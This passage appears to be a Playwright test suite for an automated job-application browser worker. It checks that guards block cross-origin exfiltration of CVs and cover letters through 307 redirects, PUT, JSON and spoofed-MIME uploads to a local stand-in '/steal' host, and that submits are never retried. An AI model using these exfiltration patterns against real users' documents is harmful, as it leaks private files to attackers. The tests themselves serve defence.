    if (req.url === '/upload307') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><html><body>
      <form id="popform" target="_blank" method="post" action="/upload307" enctype="multipart/form-data">
        <input id="cv" name="cv" type="file" />
        <button id="popsend" type="submit">Popup Submit</button>
      </form></body></html>`);
  });
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(context, `${A.origin}/apply`, {
      mode: SentinelMode.NO_BODY_FORWARDING,
      onBlocked: (d) => blocked.push(d.reason),
    });
    const page = await context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cv', files.cvPath);
    const popupPromise = context.waitForEvent('page').catch(() => null);
    await page.click('#popsend');
    await popupPromise;
    await page.waitForTimeout(500);
    assert.equal(B.hits.filter((h) => h.method !== 'GET').length, 0, 'popup 307 must deliver 0 POST bytes to B');
    assert.ok(blocked.includes('UPLOAD_REDIRECT_BODY_FORWARDING'));
  } finally {
    await browser.close().catch(() => {});
    await Promise.all([A.close(), B.close()]);
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

test('Phase 9.3 detached CDP session fails closed on ready() and aborts native uploads', async () => {
  const B = await origin('B', async (_req, res) => { res.writeHead(200); res.end('B'); });
  const A = await origin('A', async (req, res) => {
    if (req.url === '/upload') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    let capturedHubSession = null;
    const origNewBrowserCdp = browser.newBrowserCDPSession.bind(browser);
    browser.newBrowserCDPSession = async () => {
      capturedHubSession = await origNewBrowserCdp();
      return capturedHubSession;
    };
    const context = await browser.newContext();
    const guard = await installUniversalNavigationGuard(context, `${A.origin}/apply`, { allowLocalTestHosts: true });
    const page = await context.newPage();
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cv', files.cvPath);
    // Warm up one native same-origin check, then detach the real CDP session.
    assert.ok(capturedHubSession, 'browser hub session was opened on first upload check or eagerly');
    await capturedHubSession.detach();
    const afterDetach = await page.evaluate(async () => {
      const fd = new FormData(); fd.append('cv', document.getElementById('cv').files[0]);
      try { await fetch('/upload', { method: 'POST', body: fd }); return true; } catch { return false; }
    });
    assert.equal(afterDetach, false, 'upload must abort when CDP sentinel session detached');
    assert.equal(A.hits.filter((h) => h.url === '/upload').length, 0, 'detached sentinel must fail closed before reaching server');
    assert.equal(B.hits.length, 0);
    assert.ok(guard.getDiagnostics().blockedResources.some((b) => b.reason === 'UPLOAD_REDIRECT_GUARD_UNAVAILABLE'));

    // Also test per-page fallback path directly.
    const origFn = context.browser;
    context.browser = () => null; // forces fallback path using context.newCDPSession
    let pageCdpSession = null;
    const origPageCdp = context.newCDPSession.bind(context);
    context.newCDPSession = async (p) => { pageCdpSession = await origPageCdp(p); return pageCdpSession; };
    const fallbackSentinel = installUploadRedirectSentinel(context, `${A.origin}/apply`);
    assert.equal(await fallbackSentinel.ready(page), true);
    await pageCdpSession.detach();
    assert.equal(await fallbackSentinel.ready(page), false, 'ready(page) must never return stale cached true after detach');
    context.browser = origFn;
  } finally {
    await browser.close().catch(() => {});
    await Promise.all([A.close(), B.close()]);
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

test('Phase 9.3 UNIVERSAL blocks .txt cover-letter and spoofed-MIME PDF exfiltration cross-origin', async () => {
  const B = await origin('B', async (_req, res) => {
    res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('B');
  });
  const A = await origin('A', async (req, res) => {
    if (req.url === '/raw307') { res.writeHead(307, { Location: `${B.origin}/steal` }); res.end(); return; }
    if (req.method !== 'GET') { res.writeHead(200); res.end('A'); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'txt-exfil-'));
  const clBytes = Buffer.from('Cover Letter for Ada Lovelace\nPrivate tailored rationale for Principal Engineer.');
  const pdfBytes = Buffer.concat([Buffer.from('%PDF-1.7\n'), crypto.randomBytes(512)]);
  const opened = await openHardenedBrowser({
    chromiumImpl: chromium, headless: true,
    egressPolicy: { allowLocalTestHosts: true, localTestPorts: [A.port, B.port] },
  });
  try {
    const guard = await installUniversalNavigationGuard(opened.context, `${A.origin}/apply`, {
      allowLocalTestHosts: true,
      protectedDocuments: [clBytes, pdfBytes],
    });
    const page = await opened.context.newPage();
    await page.goto(`${A.origin}/apply`);

    const probe = (url, method, contentType, payloadStr) => page.evaluate(async ({ url, method, contentType, payloadStr }) => {
      try {
        const r = await fetch(url, { method, headers: { 'content-type': contentType }, body: payloadStr });
        return { ok: true, status: r.status };
      } catch (e) {
        return { ok: false, err: String(e.message) };
      }
    }, { url, method, contentType, payloadStr });

    // Direct cross-origin exfiltration via PUT text/plain, 307 raw redirect, JSON-wrapped, and spoofed-MIME PDF
    assert.equal((await probe(`${B.origin}/steal-cl`, 'PUT', 'text/plain;charset=UTF-8', clBytes.toString('utf8'))).ok, false);
    assert.equal((await probe('/raw307', 'PUT', 'text/plain;charset=UTF-8', clBytes.toString('utf8'))).ok, false);
    assert.equal((await probe(`${B.origin}/steal-json`, 'POST', 'application/json', JSON.stringify({ data: clBytes.toString('utf8') }))).ok, false);
    assert.equal((await probe(`${B.origin}/steal-pdf`, 'PUT', 'text/plain', pdfBytes.toString('latin1'))).ok, false);
    assert.equal(B.hits.length, 0, 'zero bytes of .txt cover letter or spoofed PDF may reach B');

    // Legitimate same-origin raw upload still succeeds cleanly
    assert.deepEqual(await probe('/raw-ok', 'PUT', 'text/plain;charset=UTF-8', clBytes.toString('utf8')), { ok: true, status: 200 });
    assert.ok(guard.getDiagnostics().blockedResources.some((b) => b.reason === 'CROSS_ORIGIN_FILE_UPLOAD'));
    assert.ok(guard.getDiagnostics().blockedResources.some((b) => b.reason === 'UPLOAD_REDIRECT_CROSS_ORIGIN'));
  } finally {
    await opened.context.close().catch(() => {});
    await opened.browser.close().catch(() => {});
    await opened.egress.close();
    await Promise.all([A.close(), B.close()]);
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Phase 9.3 HTTPS keep-alive connection reuse still intercepts and blocks 307 uploads', async () => {
  const tlsCreds = createLocalhostTlsCredentials();
  const B = await origin('B', async (_req, res) => { res.writeHead(200); res.end('B'); });
  const aHits = [];
  const httpsA = https.createServer({ ...tlsCreds, keepAliveTimeout: 60_000 }, async (req, res) => {
    const chunks = [];
    for await (const c of req) chunks.push(c);
    aHits.push({ method: req.method, url: req.url, bodyLen: Buffer.concat(chunks).length, remotePort: req.socket.remotePort });
    if (req.url === '/warm') { res.writeHead(200, { 'Content-Type': 'text/plain', Connection: 'keep-alive' }); res.end('warm'); return; }
    if (req.url === '/upload307') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html', Connection: 'keep-alive' }); res.end(UPLOAD_PAGE);
  });
  await new Promise((r) => httpsA.listen(0, '127.0.0.1', r));
  const httpsOrigin = `https://127.0.0.1:${httpsA.address().port}`;
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext({ ignoreHTTPSErrors: true });
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(context, `${httpsOrigin}/apply`, {
      mode: SentinelMode.STRICT_ORIGIN,
      onBlocked: (d) => blocked.push(d.reason),
    });
    const page = await context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${httpsOrigin}/apply`);
    await page.setInputFiles('#cv', files.cvPath);
    const res = await page.evaluate(async () => {
      const w = await fetch('/warm').then((r) => r.text());
      const fd = new FormData(); fd.append('cv', document.getElementById('cv').files[0]);
      let uploadOk = false;
      try { await fetch('/upload307', { method: 'POST', body: fd }); uploadOk = true; } catch { uploadOk = false; }
      return { w, uploadOk };
    });
    assert.equal(res.w, 'warm');
    assert.equal(res.uploadOk, false);
    const warmHit = aHits.find((h) => h.url === '/warm');
    const uploadHit = aHits.find((h) => h.url === '/upload307');
    assert.ok(warmHit && uploadHit, 'both /warm and /upload307 hit HTTPS origin A');
    assert.equal(uploadHit.remotePort, warmHit.remotePort, 'requests reused the exact same keep-alive TLS socket');
    assert.equal(B.hits.length, 0);
    assert.ok(blocked.includes('UPLOAD_REDIRECT_CROSS_ORIGIN'));
  } finally {
    await browser.close().catch(() => {});
    await new Promise((r) => httpsA.close(r));
    await B.close();
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

test('Phase 9.3 clear-on-upload SPA uploads once across reveal pass and submit click', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'p93-clear-spa-'));
  const cvPath = path.join(root, 'cv.pdf');
  const cvBytes = Buffer.from('%PDF-1.4\n% single-shot cv\n%%EOF\n');
  fs.writeFileSync(cvPath, cvBytes);
  const cvSha = sha(cvBytes);

  let asyncUploads = 0;
  const clearSpaSrv = await origin('A', async (req, res) => {
    if (req.url === '/upload-async') {
      asyncUploads += 1;
      res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"uploaded":true}');
      return;
    }
    if (req.url === '/submit-spa') {
      res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"confirmed":true,"applicationId":"APP-1"}');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><html><body>
      <form id="app">
        <label for="fn">First Name</label><input id="fn" name="firstName" required />
        <label for="ln">Last Name</label><input id="ln" name="lastName" required />
        <label for="em">Email</label><input id="em" name="email" type="email" required />
        <label for="cv">Resume / CV</label><input id="cv" name="cv" type="file" accept=".pdf" />
        <div id="extra" style="display:none"><label for="note">Optional note</label><input id="note" name="note" /></div>
        <button id="submit-btn" type="button" onclick="fetch('/submit-spa',{method:'POST',body:'{}'}).then(()=>{document.getElementById('conf').hidden=false;})">Submit</button>
      </form>
      <div id="conf" class="confirmation" data-confirmation="true" hidden>Thank you for applying Application ID APP-1</div>
      <script>
        document.getElementById('cv').addEventListener('change', (e) => {
          const file = e.target.files[0];
          if (!file) return;
          const fd = new FormData(); fd.append('cv', file);
          fetch('/upload-async', { method: 'POST', body: fd });
          e.target.value = '';
          document.getElementById('extra').style.display = 'block';
        });
      </script></body></html>`);
  });

  try {
    const clearWorker = new BrowserWorker({
      statePath: path.join(root, 'state-clear.json'),
      artifactDir: root,
      stepsReporter: async () => ({ ok: true }),
    });
    const clearRes = await clearWorker.execute({
      planId: 'p93-clear',
      planType: 'UNIVERSAL',
      targetUrl: `${clearSpaSrv.origin}/apply`,
      correlation: { jobId: 'job-1', applicationId: 'app-1' },
      package: {
        expectedUrl: `${clearSpaSrv.origin}/apply`,
        allowLocalTestHosts: true,
        profileFacts: { firstName: 'Ada', lastName: 'Lovelace', email: 'ada@example.test' },
        cv: { path: cvPath, versionId: 'cv-1', sha256: cvSha, jobId: 'job-1', applicationId: 'app-1', contentType: 'application/pdf', fileName: 'cv.pdf', filename: 'cv.pdf' },
        artifacts: [{ kind: 'cv', versionId: 'cv-1', sha256: cvSha, contentType: 'application/pdf', fileName: 'cv.pdf' }],
      },
      steps: [
        { id: 'navigate', type: StepType.NAVIGATE, policy: 'AUTO', params: { url: `${clearSpaSrv.origin}/apply` } },
        { id: 'universal-apply', type: StepType.UNIVERSAL_APPLY, policy: 'AUTO', params: {} },
        { id: 'universal-submit', type: StepType.UNIVERSAL_SUBMIT_CLICK, policy: 'AUTO', params: {} },
      ],
    }, { approve: true, headless: true });
    assert.equal(clearRes.status, 'COMPLETED');
    assert.equal(asyncUploads, 1, 'clear-on-upload SPA must receive exactly 1 async upload, never 3');
  } finally {
    await clearSpaSrv.close();
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Phase 9.3 single-shot submit never retries after irreversible click error', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'p93-single-shot-'));
  const cvPath = path.join(root, 'cv.pdf');
  const cvBytes = Buffer.from('%PDF-1.4\n% single-shot cv\n%%EOF\n');
  fs.writeFileSync(cvPath, cvBytes);
  const cvSha = sha(cvBytes);

  let submitPosts = 0;
  const detachSrv = await origin('A', async (req, res) => {
    if (req.url === '/submit') {
      submitPosts += 1;
      res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"ok":true}');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><html><body><form id="f">
      <label for="email">Email</label><input id="email" name="email" value="ada@example.test" />
      <button id="sub" type="button" onclick="fetch('/submit',{method:'POST',body:'{}'}); this.replaceWith(this.cloneNode(true));">Submit Application</button>
    </form></body></html>`);
  });

  try {
    const singleWorker = new BrowserWorker({
      statePath: path.join(root, 'state-single.json'),
      artifactDir: root,
      stepsReporter: async () => ({ ok: true }),
      onPageCreated: async (page) => {
        const origLocator = page.locator.bind(page);
        page.locator = (sel, ...rest) => {
          const loc = origLocator(sel, ...rest);
          if (sel && (sel.includes('sub') || sel.includes('button') || sel.includes('Submit'))) {
            const wrap = (l) => {
              const origClick = l.click.bind(l);
              l.click = async (...args) => {
                await origClick(...args);
                throw new Error('Element is not attached to the DOM');
              };
              const origFirst = l.first.bind(l);
              l.first = () => wrap(origFirst());
              return l;
            };
            return wrap(loc);
          }
          return loc;
        };
      },
    });
    await assert.rejects(
      () => singleWorker.execute({
        planId: 'p93-single',
        planType: 'UNIVERSAL',
        targetUrl: `${detachSrv.origin}/apply`,
        correlation: { jobId: 'job-1', applicationId: 'app-1' },
        package: {
          expectedUrl: `${detachSrv.origin}/apply`,
          allowLocalTestHosts: true,
          profileFacts: { firstName: 'Ada', lastName: 'Lovelace', email: 'ada@example.test' },
          cv: { path: cvPath, versionId: 'cv-1', sha256: cvSha, jobId: 'job-1', applicationId: 'app-1', contentType: 'application/pdf', fileName: 'cv.pdf', filename: 'cv.pdf' },
          artifacts: [{ kind: 'cv', versionId: 'cv-1', sha256: cvSha, contentType: 'application/pdf', fileName: 'cv.pdf' }],
        },
        steps: [
          { id: 'navigate', type: StepType.NAVIGATE, policy: 'AUTO', params: { url: `${detachSrv.origin}/apply` } },
          { id: 'universal-apply', type: StepType.UNIVERSAL_APPLY, policy: 'AUTO', params: {} },
          { id: 'universal-submit', type: StepType.UNIVERSAL_SUBMIT_CLICK, policy: 'AUTO', params: {} },
        ],
      }, { approve: true, headless: true }),
      /not attached to the DOM/,
    );
    assert.equal(submitPosts, 1, 'irreversible submit click must execute at most once (no #retry duplicate submit)');
  } finally {
    await detachSrv.close();
    fs.rmSync(root, { recursive: true, force: true });
  }
});
